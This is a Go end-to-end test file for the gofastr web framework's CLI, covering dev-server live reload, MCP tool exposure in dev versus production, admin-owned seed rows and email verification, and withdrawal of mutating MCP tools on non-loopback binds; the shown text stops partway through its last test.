package main

import (
	"bytes"
	"context"
	"database/sql"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/DonaldMurillo/gofastr/battery/log"
	"github.com/DonaldMurillo/gofastr/cmd/gofastr/internal/appgen"
	"github.com/DonaldMurillo/gofastr/cmd/gofastr/internal/clitest"
	"github.com/DonaldMurillo/gofastr/cmd/gofastr/internal/devcmd"
	"github.com/DonaldMurillo/gofastr/cmd/gofastr/internal/generatecmd"
	"github.com/DonaldMurillo/gofastr/cmd/gofastr/internal/initcmd"
	"github.com/DonaldMurillo/gofastr/cmd/gofastr/internal/project"
	"github.com/DonaldMurillo/gofastr/cmd/gofastr/internal/verifycmd"
	"github.com/DonaldMurillo/gofastr/codegen"
	"github.com/DonaldMurillo/gofastr/core-ui/html"
	"github.com/DonaldMurillo/gofastr/core/mcp"
	"github.com/DonaldMurillo/gofastr/core/render"
	"github.com/DonaldMurillo/gofastr/core/schema"
	"github.com/DonaldMurillo/gofastr/framework"
	"github.com/DonaldMurillo/gofastr/framework/contracts"
	"github.com/DonaldMurillo/gofastr/framework/entity"
	"github.com/DonaldMurillo/gofastr/framework/ui"
	"github.com/DonaldMurillo/gofastr/internal/chromedptest"
	"github.com/DonaldMurillo/gofastr/internal/devstate"
	"github.com/DonaldMurillo/gofastr/internal/sqltest"
	_ "github.com/DonaldMurillo/gofastr/sqlite/stdlib"
	"github.com/chromedp/chromedp"
	"gopkg.in/yaml.v3"
)

var (
	testAppSpecBin  = clitest.TestExecutablePath("generated-app-spec-app")
	initScaffoldBin = clitest.TestExecutablePath("scaffold-app")
)

func testAppSpecTree(t *testing.T) (dir, appBin string) {
	t.Helper()
	repoRoot := clitest.RepoRootDir(t)
	dir = clitest.SharedTree(t, "test-app-spec", func(dir string) error {
		return generateTestAppSpecApp(repoRoot, dir)
	})
	return dir, filepath.Join(dir, testAppSpecBin)
}

func generateTestAppSpecApp(repoRoot, dir string) error {
	goVersion, err := clitest.RepoGoVersion(repoRoot)
	if err != nil {
		return fmt.Errorf("repoGoVersion: %w", err)
	}
	goMod := "module example.com/demo\n\ngo " + goVersion + "\n\nrequire github.com/DonaldMurillo/gofastr v0.0.0\n\nreplace github.com/DonaldMurillo/gofastr => " + repoRoot + "\n"
	if err := os.Mkdir(filepath.Join(dir, "public"), 0o700); err != nil {
		return err
	}
	for _, f := range []struct{ name, content string }{
		{"go.mod", goMod}, {"gofastr.yml", clitest.TestAppSpecYAML()}, {"public/hello.txt", "static from generated app"},
	} {
		if err := os.WriteFile(filepath.Join(dir, filepath.FromSlash(f.name)), []byte(f.content), 0o600); err != nil {
			return err
		}
	}
	if err := clitest.CopyGoSum(repoRoot, dir); err != nil {
		return fmt.Errorf("copy go.sum: %w", err)
	}
	cli, err := clitest.GofastrTestBinary()
	if err != nil {
		return fmt.Errorf("build gofastr: %w", err)
	}
	if err := runIn(dir, nil, cli, "generate", "app", "gofastr.yml"); err != nil {
		return err
	}
	if _, err := os.Stat(filepath.Join(dir, "main.go")); err != nil {
		return fmt.Errorf("generated app entrypoint missing: %w", err)
	}
	if err := runIn(dir, nil, "go", "mod", "tidy"); err != nil {
		return err
	}
	return runIn(dir, nil, "go", "build", "-o", filepath.Join(dir, testAppSpecBin), ".")
}

func initScaffoldTree(t *testing.T) (project, appBin string) {
	t.Helper()
	repoRoot := clitest.RepoRootDir(t)
	dir := clitest.SharedTree(t, "init-blog", func(dir string) error {
		cli, err := clitest.GofastrTestBinary()
		if err != nil {
			return fmt.Errorf("build gofastr: %w", err)
		}
		if err := runIn(dir, nil, cli, "init", "blog"); err != nil {
			return err
		}
		project := filepath.Join(dir, "blog")
		if err := setUpGeneratedModule(repoRoot, project); err != nil {
			return err
		}
		return runIn(project, []string{"GOFLAGS=-mod=mod"}, "go", "build", "-o", filepath.Join(dir, initScaffoldBin), ".")
	})
	return filepath.Join(dir, "blog"), filepath.Join(dir, initScaffoldBin)
}

func runIn(dir string, env []string, name string, args ...string) error {
	cmd := exec.Command(name, args...)
	cmd.Dir = dir
	cmd.Env = append(os.Environ(), env...)
	if out, err := cmd.CombinedOutput(); err != nil {
		return fmt.Errorf("%s %v: %w\n%s", filepath.Base(name), args, err, out)
	}
	return nil
}

func waitLiveReady(ctx context.Context, count int64, timeout time.Duration) error {
	return chromedp.Do(ctx, chromedp.Poll[chromedp.Void](fmt.Sprintf(`window.__readyCount >= %d`, count), chromedp.WithPollingTimeout(timeout)))
}

func pollLiveReload(ctx context.Context, timeout time.Duration) error {
	deadline := time.Now().Add(timeout)
	for {
		var reloaded bool
		if err := chromedp.Do(ctx, chromedptest.EvalInto(`window.__sameBuildDocument !== true`, &reloaded)); err != nil {
			return err
		}
		if reloaded {
			return fmt.Errorf("location.reload() was called on same-build-ID reconnect")
		}
		if !time.Now().Before(deadline) {
			return nil
		}
		time.Sleep(10 * time.Millisecond)
	}
}

func TestLivereloadProbesFailClosed(t *testing.T) {
	t.Parallel()
	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		fmt.Fprint(w, `<!doctype html><script>window.__readyCount = 0;</script>`)
	}))
	t.Cleanup(server.Close)
	ctx := chromedptest.Context(t)
	if err := chromedp.Do(ctx, chromedp.Navigate(server.URL), chromedp.Evaluate[chromedp.Void](`window.__sameBuildDocument = true`)); err != nil {
		t.Fatal(err)
	}
	if err := waitLiveReady(ctx, 2, 100*time.Millisecond); err == nil {
		t.Error("missing reconnect-ready event was accepted")
	}
	cancelled, cancel := context.WithCancel(ctx)
	cancel()
	if err := pollLiveReload(cancelled, 100*time.Millisecond); err == nil {
		t.Error("failed reload-state reads were accepted")
	}
	if err := pollLiveReload(ctx, 0); err != nil {
		t.Fatalf("successful no-reload read failed: %v", err)
	}
	if err := chromedp.Do(ctx, chromedp.Evaluate[chromedp.Void](`window.__readyCount = 3; delete window.__sameBuildDocument`)); err != nil {
		t.Fatal(err)
	}
	if err := waitLiveReady(ctx, 3, time.Second); err != nil {
		t.Fatalf("observed ready count refused: %v", err)
	}
	if err := pollLiveReload(ctx, 0); err == nil {
		t.Error("observed reload was accepted")
	}
	if err := chromedp.Do(ctx, chromedp.Evaluate[chromedp.Void](`window.__sameBuildDocument = true`), chromedp.Reload()); err != nil {
		t.Fatal(err)
	}
	if err := pollLiveReload(ctx, 0); err == nil {
		t.Error("replacement document accepted as original page")
	}
}

func waitForBody(t *testing.T, url string, timeout time.Duration, devOut *clitest.SyncBuffer) string {
	t.Helper()
	deadline := time.Now().Add(timeout)
	var last string
	for time.Now().Before(deadline) {
		resp, err := http.Get(url)
		if err == nil {
			b, readErr := io.ReadAll(resp.Body)
			_ = resp.Body.Close()
			if readErr == nil && resp.StatusCode == http.StatusOK {
				return string(b)
			}
			last = fmt.Sprintf("status=%d", resp.StatusCode)
		} else {
			last = err.Error()
		}
		time.Sleep(500 * time.Millisecond)
	}
	t.Fatalf("server never became ready (%s); output:\n%s", last, devOut.String())
	return ""
}

func injectMarkerIntoGeneratedGo(t *testing.T, dir, target, replacement string) {
	t.Helper()
	entries, err := os.ReadDir(dir)
	if err != nil {
		t.Fatal(err)
	}
	for _, e := range entries {
		if e.IsDir() || !strings.HasSuffix(e.Name(), ".go") {
			continue
		}
		path := filepath.Join(dir, e.Name())
		src, err := os.ReadFile(path)
		if err != nil {
			t.Fatal(err)
		}
		if strings.Contains(string(src), target) {
			if err := os.WriteFile(path, []byte(strings.Replace(string(src), target, replacement, 1)), 0o644); err != nil {
				t.Fatal(err)
			}
			return
		}
	}
	t.Fatalf("no generated .go file contains %q", target)
}

func TestE2E_DevLoop_AppSpecApp(t *testing.T) {
	if testing.Short() {
		t.Skip("dev-loop e2e: compiles and serves a generated app")
	}
	clitest.VariantBuild(t)
	shared, _ := testAppSpecTree(t)
	dir := clitest.CopyTree(t, shared)
	bin, port := clitest.BuildGofastrBinary(t), clitest.NextE2EPort(t)
	ctx, cancel := context.WithCancel(context.Background())
	dev := exec.CommandContext(ctx, bin, "dev", "-p", port, "--dir", dir)
	dev.Env = append(append(os.Environ(), clitest.DevTempEnv(t)...),
		"PORT=localhost:"+port, "DATABASE_URL=file:"+filepath.Join(dir, "devloop.db"), "GOFASTR_ISOLATION=off")
	var devOut clitest.SyncBuffer
	dev.Stdout, dev.Stderr = &devOut, &devOut
	clitest.ConfigureTestProcessGroup(dev)
	if err := dev.Start(); err != nil {
		t.Fatalf("start gofastr dev: %v", err)
	}
	t.Cleanup(func() { _ = clitest.KillTestProcessTree(dev); cancel(); _ = dev.Wait() })

	base := "http://localhost:" + port
	body := waitForBody(t, base+"/", 90*time.Second, &devOut)
	if !strings.Contains(body, "/__livereload.js") || !strings.Contains(body, "Generated from YAML.") {
		t.Fatalf("generated page missing livereload or heading:\n%s", clitest.Clip(body))
	}
	resp, err := http.Get(base + "/__livereload.js")
	if err != nil || resp.StatusCode != http.StatusOK {
		t.Fatalf("livereload script: err=%v status=%v", err, resp)
	}
	_, _ = io.Copy(io.Discard, resp.Body)
	_ = resp.Body.Close()

	const marker = "HMR-LOOP-ALIVE"
	injectMarkerIntoGeneratedGo(t, dir, "Generated from YAML.", "Generated from YAML. "+marker)
	for deadline := time.Now().Add(120 * time.Second); time.Now().Before(deadline); time.Sleep(500 * time.Millisecond) {
		if resp, err := http.Get(base + "/"); err == nil {
			b, _ := io.ReadAll(resp.Body)
			_ = resp.Body.Close()
			if strings.Contains(string(b), marker) {
				return
			}
		}
	}
	t.Fatalf("edited content never served; dev output:\n%s", devOut.String())
}

func startAppSpecProc(t *testing.T, dir, appBin, dbPath string, extraEnv ...string) (base string, stop func()) {
	t.Helper()
	port := clitest.NextE2EPort(t)
	ctx, cancel := context.WithCancel(context.Background())
	cmd := exec.CommandContext(ctx, appBin)
	cmd.Dir = dir
	cmd.Env = append(append(os.Environ(), clitest.DevTempEnv(t)...), "PORT=localhost:"+port, "DATABASE_URL=file:"+dbPath)
	cmd.Env = append(cmd.Env, extraEnv...)
	var out clitest.SyncBuffer
	cmd.Stdout, cmd.Stderr = &out, &out
	clitest.ConfigureTestProcessGroup(cmd)
	if err := cmd.Start(); err != nil {
		cancel()
		t.Fatalf("start generated app: %v", err)
	}
	stopped := false
	stop = func() {
		if stopped {
			return
		}
		stopped = true
		cancel()
		_ = clitest.KillTestProcessTree(cmd)
		_ = cmd.Wait()
	}
	t.Cleanup(stop)
	base = "http://localhost:" + port
	waitForBody(t, base+"/", 90*time.Second, &out)
	return base, stop
}

func checkMCPDevContracts(t *testing.T, base string) {
	t.Helper()
	tools := mcpToolNames(t, base)
	for _, want := range []string{
		"posts_list", "posts_create", "app_routes", "app_modules", "app_readiness",
		"framework_docs_list", "framework_docs_get", "framework_docs_search",
		"log_recent", "log_filter", "log_metrics", "log_set_level",
		"app_module_enable", "app_module_disable", "users_list", "users_create", "users_update",
	} {
		if !tools[want] {
			t.Errorf("tools/list missing %q; got %v", want, sortedKeys(tools))
		}
	}
	if t.Failed() {
		t.FailNow()
	}
	req, _ := http.NewRequest(http.MethodGet, base+"/mcp", nil)
	req.Header.Set("Accept", "text/event-stream")
	getCtx, getCancel := context.WithTimeout(context.Background(), 3*time.Second)
	defer getCancel()
	if resp, err := http.DefaultClient.Do(req.WithContext(getCtx)); err == nil {
		if resp.StatusCode != http.StatusOK {
			t.Errorf("GET /mcp = %d, want 200", resp.StatusCode)
		}
		_ = resp.Body.Close()
	} else if !strings.Contains(err.Error(), "context deadline exceeded") {
		t.Errorf("GET /mcp: %v", err)
	}
	for _, path := range []string{"/mcp/server-card", "/.well-known/mcp/server-card.json", "/.well-known/mcp/catalog.json"} {
		resp, err := http.Get(base + path)
		if err != nil {
			t.Fatalf("GET %s: %v", path, err)
		}
		_, _ = io.Copy(io.Discard, resp.Body)
		_ = resp.Body.Close()
		if resp.StatusCode != http.StatusOK {
			t.Errorf("GET %s = %d, want 200", path, resp.StatusCode)
		}
	}
	var routes struct{ Count int }
	mcpCallTool(t, base, "app_routes", &routes)
	if routes.Count == 0 {
		t.Error("app_routes returned 0 routes")
	}
	var recent struct{ Entries []map[string]any }
	mcpCallTool(t, base, "log_recent", &recent)
	if len(recent.Entries) == 0 {
		t.Error("log_recent returned 0 entries")
	}
}

func TestE2E_MCP_AppSpecApp(t *testing.T) {
	if testing.Short() {
		t.Skip("mcp e2e: compiles and serves a generated app")
	}
	clitest.VariantBuild(t)
	dir, appBin := testAppSpecTree(t)
	dbPath := filepath.Join(t.TempDir(), "mcp-e2e.db")
	base, stop := startAppSpecProc(t, dir, appBin, dbPath, "GOFASTR_DEV=1")
	checkMCPDevContracts(t, base)
	stop()

	prodBase, _ := startAppSpecProc(t, dir, appBin, dbPath)
	prodTools := mcpToolNames(t, prodBase)
	for _, banned := range []string{
		"log_recent", "log_filter", "log_metrics", "log_set_level",
		"app_module_enable", "app_module_disable", "users_list", "users_create",
	} {
		if prodTools[banned] {
			t.Errorf("prod-mode /mcp exposes %q", banned)
		}
	}
	if !prodTools["posts_list"] || !prodTools["app_routes"] {
		t.Error("prod-mode /mcp lost posts_list or app_routes")
	}
}

func mcpToolNames(t *testing.T, base string) map[string]bool {
	t.Helper()
	body := mcpPost(t, base, `{"jsonrpc":"2.0","id":1,"method":"tools/list"}`)
	var r struct {
		Result struct {
			Tools []struct{ Name string } `json:"tools"`
		} `json:"result"`
	}
	if err := json.Unmarshal(body, &r); err != nil {
		t.Fatalf("tools/list decode: %v", err)
	}
	out := make(map[string]bool, len(r.Result.Tools))
	for _, tool := range r.Result.Tools {
		out[tool.Name] = true
	}
	return out
}

func mcpCallTool(t *testing.T, base, name string, out any) {
	t.Helper()
	body := mcpPost(t, base, fmt.Sprintf(`{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":%q,"arguments":{}}}`, name))
	var r struct {
		Error  *struct{ Message string } `json:"error"`
		Result struct {
			Content []struct{ Text string } `json:"content"`
		} `json:"result"`
	}
	if err := json.Unmarshal(body, &r); err != nil || r.Error != nil || len(r.Result.Content) == 0 {
		t.Fatalf("tools/call %s failed (%v): %s", name, err, body)
	}
	if err := json.Unmarshal([]byte(r.Result.Content[0].Text), out); err != nil {
		t.Fatalf("tools/call %s payload decode: %v", name, err)
	}
}

func mcpPost(t *testing.T, base, payload string) []byte {
	t.Helper()
	resp, err := http.Post(base+"/mcp", "application/json", bytes.NewReader([]byte(payload)))
	if err != nil {
		t.Fatalf("POST /mcp: %v", err)
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(resp.Body)
	if err != nil || resp.StatusCode != http.StatusOK {
		t.Fatalf("POST /mcp = %d (%v): %s", resp.StatusCode, err, body)
	}
	return body
}

const seedOrderAppSpecYAML = `app:
  name: SeedOrder
  module: example.com/seedorder
  db:
    driver: sqlite
    url: file:seedorder.db
  auth:
    enabled: true
    dev_mode: false
    jwt_secret: ${JWT_SECRET}
  admin:
    enabled: true
    seed_email: admin@example.com
    seed_password: seed-pw-123
entities:
  - name: posts
    crud: true
    owner_field: owner_id
    fields:
      - name: title
        type: string
        required: true
  - name: gauges
    crud: true
    owner_field: owner_id
    fields:
      - name: code
        type: string
        required: true
        unique: true
        max: 3
      - name: slot
        type: int
        required: true
        unique: true
        min: 100
      - name: price
        type: decimal
        required: true
        min: 2000
        max: 2000.5
      - name: day
        type: date
      - name: fee
        type: decimal
screens:
  - name: home
    route: /
    title: Home
    body:
      - type: heading
        level: 1
        text: SeedOrder
seed:
  - entity: posts
    rows:
      - title: Owner-scoped seed post
  - entity: gauges
    count: 40
    rows:
      - code: N
        slot: 1000
        price: 2000
        day: null
        fee: null
`

func TestAppSpecSeed_OwnerScopedRowsOnFreshDB(t *testing.T) {
	t.Parallel()
	if testing.Short() {
		t.Skip("boots a generated app against a fresh DB")
	}
	clitest.VariantBuild(t, "cmd/gofastr/internal/appgen/appspec_shell_register.go", "cmd/gofastr/internal/appgen/appspec_main.go", "cmd/gofastr/internal/appgen/appspec.go", "cmd/gofastr/internal/appspec/seed.go", "cmd/gofastr/internal/appspec/seed_values.go")
	dir, appBin := buildSeedOrderApp(t)
	a := &seedOrderApp{t: t, dir: dir, bin: appBin, dbFile: filepath.Join(dir, "seedorder.db")}
	stop := a.boot()

	// Query the DB file directly: the seed must have written owner-scoped rows
	// stamped with the bootstrap admin's id. With the bug the data-seed hook
	// runs before the admin exists, so the owner-context guard rejects every
	// CreateOne and the table stays empty.
	dbq, err := sql.Open("sqlite3", a.dbFile)
	if err != nil {
		t.Fatalf("open db: %v", err)
	}
	defer dbq.Close()
	a.db = dbq
	a.checkOwnedRows()
	a.checkGeneratedRows()
	a.checkAdminVerified()
	if t.Failed() {
		t.FailNow()
	}
	stop()

	// An admin seeded before email_verified existed is marked on the next
	// boot.
	if !a.rebootVerified(`["admin","user"]`) {
		t.Errorf("an existing bootstrap admin stayed unverified after a boot")
	}
	// An account without the admin role at the seed address was not
	// seeded: someone else registered it, and it must stay unproven.
	if a.rebootVerified(`["user"]`) {
		t.Errorf("the seed marked a non-admin account at the seed address verified")
	}

	// A setup error returns to MainFunc, which prints it and exits 1:
	// production auth without a JWT secret, and a locale file that is
	// not JSON.
	a.bootFails(a.bin, "JWT_SECRET", "", "JWTSecret")
	clitest.WriteTestFile(t, filepath.Join(dir, "locales", "es.json"), "{not json")
	brokenBin := clitest.TestExecutablePath(filepath.Join(dir, "app-broken-locale"))
	build := exec.Command("go", "build", "-o", brokenBin, ".")
	build.Dir = dir
	if out, err := build.CombinedOutput(); err != nil {
		t.Fatalf("go build with a broken locale: %v\n%s", err, out)
	}
	a.bootFails(brokenBin, "", "", "locales:")
}

// bootFails runs bin with env name set to value (when name is set) and
// requires it to exit 1 before serving, printing want.
func (a *seedOrderApp) bootFails(bin, name, value, want string) {
	t := a.t
	t.Helper()
	ctx, cancel := context.WithTimeout(context.Background(), 90*time.Second)
	defer cancel()
	cmd := exec.CommandContext(ctx, bin)
	cmd.Dir = a.dir
	cmd.Env = append(os.Environ(),
		"PORT=localhost:"+clitest.NextE2EPort(t),
		"DATABASE_URL=file:"+a.dbFile,
		"DB_DRIVER=sqlite3",
		"ADMIN_SEED_PASSWORD=seed-pw-123",
		"JWT_SECRET=test-jwt-secret-for-seed-order",
		"GOFASTR_ISOLATION=off",
	)
	run := filepath.Base(bin)
	if name != "" {
		cmd.Env = append(cmd.Env, name+"="+value)
		run += fmt.Sprintf(" with %s=%q", name, value)
	}
	out, err := cmd.CombinedOutput()
	var exit *exec.ExitError
	if !errors.As(err, &exit) || exit.ExitCode() != 1 {
		t.Fatalf("%s: want exit 1, got %v\n%s", run, err, out)
	}
	if !strings.Contains(string(out), want) {
		t.Errorf("%s exited 1 without naming %q:\n%s", run, want, out)
	}
}

// buildSeedOrderApp generates the seed-order app spec into a module that
// replaces gofastr with this checkout and builds it, returning the module
// directory and the binary.
func buildSeedOrderApp(t *testing.T) (dir, appBin string) {
	t.Helper()
	repoRoot, err := filepath.Abs(filepath.Join("..", ".."))
	if err != nil {
		t.Fatal(err)
	}
	dir = t.TempDir()
	goVersion, err := clitest.RepoGoVersion(repoRoot)
	if err != nil {
		t.Fatalf("repoGoVersion: %v", err)
	}
	goMod := "module example.com/seedorder\n\ngo " + goVersion + "\n\nrequire github.com/DonaldMurillo/gofastr v0.0.0\n\nreplace github.com/DonaldMurillo/gofastr => " + repoRoot + "\n"
	clitest.WriteTestFile(t, filepath.Join(dir, "go.mod"), goMod)
	if err := clitest.CopyGoSum(repoRoot, dir); err != nil {
		t.Fatalf("copy go.sum: %v", err)
	}
	clitest.WriteTestFile(t, filepath.Join(dir, "gofastr.yml"), seedOrderAppSpecYAML)
	appBin = clitest.TestExecutablePath(filepath.Join(dir, "app"))
	for _, args := range [][]string{
		{"run", filepath.Join(repoRoot, "cmd", "gofastr"), "generate", "app", "gofastr.yml"},
		{"mod", "tidy"},
		{"build", "-o", appBin, "."},
	} {
		cmd := exec.Command("go", args...)
		cmd.Dir = dir
		if out, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("go %s: %v\n%s", args[0], err, out)
		}
	}
	return dir, appBin
}

// seedOrderApp is the built seed-order app, its database file, and the
// output of every boot.
type seedOrderApp struct {
	t      *testing.T
	dir    string
	bin    string
	dbFile string
	db     *sql.DB
	out    clitest.SyncBuffer
}

// boot starts the app, waits for it to serve, and returns its stop.
func (a *seedOrderApp) boot() (stop func()) {
	t := a.t
	port := clitest.NextE2EPort(t)
	ctx, cancel := context.WithCancel(context.Background())
	app := exec.CommandContext(ctx, a.bin)
	app.Dir = a.dir
	app.Env = append(os.Environ(),
		"PORT=localhost:"+port,
		"DATABASE_URL=file:"+a.dbFile,
		"DB_DRIVER=sqlite3",
		"ADMIN_SEED_PASSWORD=seed-pw-123",
		"JWT_SECRET=test-jwt-secret-for-seed-order",
		"GOFASTR_ISOLATION=off",
	)
	app.Stdout = &a.out
	app.Stderr = &a.out
	clitest.ConfigureTestProcessGroup(app)
	if err := app.Start(); err != nil {
		cancel()
		t.Fatalf("start app: %v", err)
	}
	var once sync.Once
	stop = func() {
		once.Do(func() {
			cancel()
			_ = clitest.KillTestProcessTree(app)
			_ = app.Wait()
		})
	}
	t.Cleanup(stop)
	waitForBody(t, "http://localhost:"+port+"/", 90*time.Second, &a.out)
	return stop
}

// checkOwnedRows checks that the seed wrote posts owned by the bootstrap
// admin.
func (a *seedOrderApp) checkOwnedRows() {
	t := a.t
	var n int
	if err := a.db.QueryRow("SELECT COUNT(*) FROM posts").Scan(&n); err != nil {
		t.Fatalf("count posts: %v", err)
	}
	if n < 1 {
		t.Errorf("owner-scoped seed rows missing on fresh DB: got %d rows, want >= 1. App output:\n%s", n, a.out.String())
	}
	var ownerID string
	if err := a.db.QueryRow("SELECT owner_id FROM posts LIMIT 1").Scan(&ownerID); err != nil {
		t.Errorf("read owner_id: %v", err)
		return
	}
	if ownerID == "" {
		t.Errorf("seeded post has empty owner_id (admin principal not on context): app output:\n%s", a.out.String())
		return
	}
	// Stronger: the owner must be the bootstrap admin, not some other user.
	var adminID string
	if err := a.db.QueryRow("SELECT id FROM auth_users WHERE email = 'admin@example.com'").Scan(&adminID); err != nil {
		t.Logf("could not read admin id for comparison: %v (non-fatal)", err)
		return
	}
	if adminID != ownerID {
		t.Errorf("seeded post owner_id %q != bootstrap admin id %q", ownerID, adminID)
	}
}

// checkGeneratedRows checks that a seed count filled bounded and unique
// columns with values the app took.
func (a *seedOrderApp) checkGeneratedRows() {
	var n int
	if err := a.db.QueryRow("SELECT COUNT(DISTINCT slot) FROM gauges WHERE slot >= 100 AND length(code) <= 3 AND (fee IS NOT NULL OR code = 'N')").Scan(&n); err != nil {
		a.t.Fatalf("count gauges: %v", err)
	}
	if n != 41 {
		a.t.Errorf("one written row and a seed count of 40 left %d gauges inside their bounds. App output:\n%s", n, a.out.String())
	}
}

// checkAdminVerified checks that the seed marks the bootstrap admin's
// address verified. The address is the operator's choice; left
// unverified, the first magic link to it claims the account and clears
// the seeded password.
func (a *seedOrderApp) checkAdminVerified() {
	var verified bool
	if err := a.db.QueryRow("SELECT email_verified FROM auth_users WHERE email = 'admin@example.com'").Scan(&verified); err != nil {
		a.t.Errorf("read admin email_verified: %v", err)
	} else if !verified {
		a.t.Errorf("bootstrap admin seeded with email_verified = false; a magic link would claim it and clear its password")
	}
}

// rebootVerified resets the admin row with roles, boots again, and reads
// back email_verified.
func (a *seedOrderApp) rebootVerified(roles string) bool {
	t := a.t
	t.Helper()
	if _, err := a.db.Exec("UPDATE auth_users SET email_verified = 0, roles = ? WHERE email = 'admin@example.com'", roles); err != nil {
		t.Fatalf("reset admin row: %v", err)
	}
	a.boot()()
	var v bool
	if err := a.db.QueryRow("SELECT email_verified FROM auth_users WHERE email = 'admin@example.com'").Scan(&v); err != nil {
		t.Fatalf("read admin email_verified: %v", err)
	}
	return v
}

// devMCPApp builds the app shape `gofastr dev` runs: GOFASTR_DEV=1, one CRUD
// entity whose MCP exposure is NOT opted in (only the dev loop implies it),
// and battery/log for the dev-implied log tools.
func devMCPApp(t *testing.T) *framework.App {
	t.Helper()
	db := sqltest.OpenMemory(t)
	app := framework.NewApp(framework.WithConfig(framework.AppConfig{Name: "devmcp-red"}), framework.WithDB(db))
	crudTrue := true
	app.Entity("notes", entity.EntityConfig{
		Table: "notes",
		Fields: []schema.Field{
			{Name: "title", Type: schema.String, Required: true},
		},
		Exposure: &entity.ExposureConfig{CRUD: &crudTrue},
	}.WithTimestamps(false))
	app.RegisterBattery(&log.Plugin{})
	return app
}

type devMCPClient struct {
	base string
}

func (c devMCPClient) call(t *testing.T, id int, method, params string) mcp.Response {
	t.Helper()
	body := fmt.Sprintf(`{"jsonrpc":"2.0","id":%d,"method":%q,"params":%s}`, id, method, params)
	req, err := http.NewRequest(http.MethodPost, c.base+"/mcp", strings.NewReader(body))
	if err != nil {
		t.Fatalf("request: %v", err)
	}
	req.Header.Set("Content-Type", "application/json")
	// The transport pins the Host header to loopback; a direct TCP client
	// sets it freely. This is the pinned-test bypass, restated.
	req.Host = "localhost"
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatalf("POST /mcp: %v", err)
	}
	defer resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("POST /mcp: status %d", resp.StatusCode)
	}
	var out mcp.Response
	if err := json.NewDecoder(resp.Body).Decode(&out); err != nil {
		t.Fatalf("decode response: %v", err)
	}
	return out
}

func (c devMCPClient) listedTools(t *testing.T) map[string]bool {
	t.Helper()
	res := c.call(t, 1, "tools/list", `{}`)
	blob, err := json.Marshal(res.Result)
	if err != nil {
		t.Fatalf("marshal tools/list result: %v", err)
	}
	var listed struct {
		Tools []struct {
			Name string `json:"name"`
		} `json:"tools"`
	}
	if err := json.Unmarshal(blob, &listed); err != nil {
		t.Fatalf("unmarshal tools/list: %v", err)
	}
	names := make(map[string]bool, len(listed.Tools))
	for _, tl := range listed.Tools {
		names[tl.Name] = true
	}
	return names
}

// startDevMCPApp boots a fresh app on bindAddr and returns it, a client
// pointed at the bound port on 127.0.0.1, and a shutdown func. macOS lets a
// 127.0.0.1:P listener share a port with a 0.0.0.0:P one and win loopback
// dials, so a parallel test's server could answer for this one ("POST /mcp:
// status 404"). Each app serves its own nonce, and a port that answers with
// another's is dropped for a fresh app.
func startDevMCPApp(t *testing.T, bindAddr string) (*framework.App, devMCPClient, func()) {
	t.Helper()
	for attempt := 0; attempt < 5; attempt++ {
		app := devMCPApp(t)
		nonce := fmt.Sprintf("devmcp-%d-%p", attempt, app)
		app.Router().GetFunc("/devmcp-whoami", func(w http.ResponseWriter, _ *http.Request) {
			_, _ = w.Write([]byte(nonce))
		})
		client, stop := bootDevMCPApp(t, app, bindAddr)
		if devMCPWhoami(client.base) == nonce {
			return app, client, stop
		}
		stop()
	}
	t.Fatal("every port answered for another server")
	return nil, devMCPClient{}, nil
}

// devMCPWhoami reads the nonce the server on base serves, "" on any failure.
func devMCPWhoami(base string) string {
	req, err := http.NewRequest(http.MethodGet, base+"/devmcp-whoami", nil)
	if err != nil {
		return ""
	}
	req.Host = "localhost"
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		return ""
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(io.LimitReader(resp.Body, 64))
	if err != nil || resp.StatusCode != http.StatusOK {
		return ""
	}
	return string(body)
}

// bootDevMCPApp starts app on bindAddr and waits until it is ready.
func bootDevMCPApp(t *testing.T, app *framework.App, bindAddr string) (devMCPClient, func()) {
	t.Helper()
	ready := make(chan string, 1)
	app.OnReady(func(addr string) { ready <- addr })
	started := make(chan error, 1)
	go func() { started <- app.Start(bindAddr) }()

	var base string
	select {
	case addr := <-ready:
		_, port, err := net.SplitHostPort(addr)
		if err != nil {
			t.Fatalf("ready addr %q: %v", addr, err)
		}
		base = "http://127.0.0.1:" + port
	case err := <-started:
		t.Fatalf("Start returned before ready: %v", err)
	case <-time.After(10 * time.Second):
		t.Fatal("Start never became ready")
	}
	shutdown := func() {
		ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
		defer cancel()
		if err := app.Shutdown(ctx); err != nil {
			t.Errorf("shutdown: %v", err)
		}
		select {
		case err := <-started:
			if err != nil {
				t.Errorf("Start: %v", err)
			}
		case <-time.After(5 * time.Second):
			t.Error("Start did not return after Shutdown")
		}
	}
	return devMCPClient{base: base}, shutdown
}

func devMCPNotesCount(t *testing.T, app *framework.App) int {
	t.Helper()
	var n int
	if err := app.DB.QueryRow("SELECT COUNT(*) FROM notes").Scan(&n); err != nil {
		t.Fatalf("count notes: %v", err)
	}
	return n
}

// TestDevMCPExposedBindDropsWrites pins that a non-loopback bind under
// GOFASTR_DEV withdraws every dev-implied MUTATING and disclosing MCP
// surface. A loopback bind of the identical app must keep them (the dev
// loop's whole point), so the withdrawal is attributable to the bind, not
// to the fixture.
func TestDevMCPExposedBindDropsWrites(t *testing.T) {
	t.Setenv("GOFASTR_DOTENV", "off")
	t.Setenv("GOFASTR_DEV", "1")
	t.Setenv("GOFASTR_ENV", "")
	t.Setenv("GOFASTR_DEV_MCP", "")
	t.Setenv("GOFASTR_DEV_MCP_EXPOSE", "")
	t.Setenv("XDG_STATE_HOME", t.TempDir())

	mutating := []string{"notes_create", "notes_update", "notes_delete", "log_set_level"}

	// Phase 1 (specificity guard): loopback bind serves the dev-implied
	// mutating tools. If this fails, the fixture is wrong, not the guard.
	_, loopClient, loopStop := startDevMCPApp(t, "127.0.0.1:0")
	defer loopStop()
	listed := loopClient.listedTools(t)
	for _, name := range mutating {
		if !listed[name] {
			t.Fatalf("fixture check: loopback dev bind must list %q (dev-implied surface); got tools %v", name, listed)
		}
	}

